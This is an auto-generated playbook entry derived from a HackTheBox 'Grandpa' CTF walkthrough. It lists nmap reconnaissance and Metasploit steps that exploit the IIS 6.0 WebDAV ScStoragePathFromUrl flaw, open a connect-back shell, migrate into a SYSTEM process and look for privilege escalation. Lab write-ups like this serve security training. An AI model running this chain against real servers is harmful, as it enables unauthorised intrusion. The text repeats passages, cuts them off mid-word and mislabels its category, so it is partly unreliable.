# Recon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8C17A9DBFAC8F9F7`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/HackTheBox/Grandpa/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Grandpa/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTFs
**Difficulty:** 

## Description

On msfconsole, we can run the following: 1. search webdav iis 6.0 2. use exploit/windows/iis/iis_webdav_scstoragepathfromurl in order to get remote code execution 3. set RHOST {target_ip} 4. set LHOST tun0 in order to have the machine connect back to yours 5. run 6. ps to find processes running with NT AUTHORITY\SYSTEM 7. migrate 3416 (pick the process id that your machine is running as described above) 8. bg to put the session into the background (keep note of the number) 9. use post/multi/recon/local_exploit_suggester in order to find scripts for privesc 10. set SESSION 1 (use whatever session number your session was backgrounded to) 11. set SHOWDESCRIPTION true to see more details for eac

## Concept

On msfconsole, we can run the following: 1. search webdav iis 6.0 2. use exploit/windows/iis/iis_webdav_scstoragepathfromurl in order to get remote code execution 3. set RHOST {target_ip} 4. set LHOST tun0 in order to have the machine connect back to yours 5. run 6. ps to find processes running with NT AUTHORITY\SYSTEM 7. migrate 3416 (pick the process id that your machine is running as described above) 8. bg to put the session into the background (keep note of the number) 9. use post/multi/recon/local_exploit_suggester in order to find scripts for privesc 10. set SESSION 1 (use whatever session number your session was backgrounded to) 11. set SHOWDESCRIPTION true to see more details for eac

## Objective

Reproduce the documented solution for Recon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- metasploit

## Tools

nmap

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} -o Grandpa.nmap

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2020-11-23 23:36 EST
Nmap scan report for {target_ip}
Host is up (0.076s latency).
Not shown: 999 filtered ports
PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 6.0
| http-methods: 
|_  Potentially risky methods: TRACE COPY PROPFIND SEARCH LOCK UNLOCK DELETE PUT MOVE MKCOL PROPPATCH
|_http-server-header: Microsoft-IIS/6.0
|_http-title: Under Construction
| http-webdav-scan: 
|   Server Type: Microsoft-IIS/6.0
|   Allowed Methods: OPTIONS, TRACE, GET, HEAD, COPY, PROPFIND, SEARCH, LOCK, UNLOCK
|   WebDAV type: Unknown
|   Public Options: OPTIONS, TRACE, GET, HEAD, DELETE, PUT, POST, COPY, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK, SEARCH
|_  Server Date: Tue, 24 Nov 2020 04:39:56 GMT
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 20.92 seconds

### analysis: metasploit

On msfconsole, we can run the following: 1. search webdav iis 6.0 2. use exploit/windows/iis/iis_webdav_scstoragepathfromurl in order to get remote code execution 3. set RHOST {target_ip} 4. set LHOST tun0 in order to have the machine connect back to yours 5. run 6. ps to find processes running with NT AUTHORITY\SYSTEM 7. migrate 3416 (pick the process id that your machine is running as described above) 8. bg to put the session into the background (keep note of the number) 9. use post/multi/reco

Documented artifact:
* Now, we should have admin access. If not, go through the process and migrate steps again
* We can cd to `C:\Documents and Settings\Harry\Desktop`
        * Using the `cat` command on the meterpreter or the `more` command on the shell, we get the user flag: `<REDACTED_HASH>`

* We can cd to `C:\Documents and Settings\Administrator\Desktop>` to get the root flag: `<REDACTED_HASH>`

**Expected:** SHOWDESCRIPTION true to see more details for each suggestion 12.

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/HackTheBox/Grandpa/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Grandpa/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
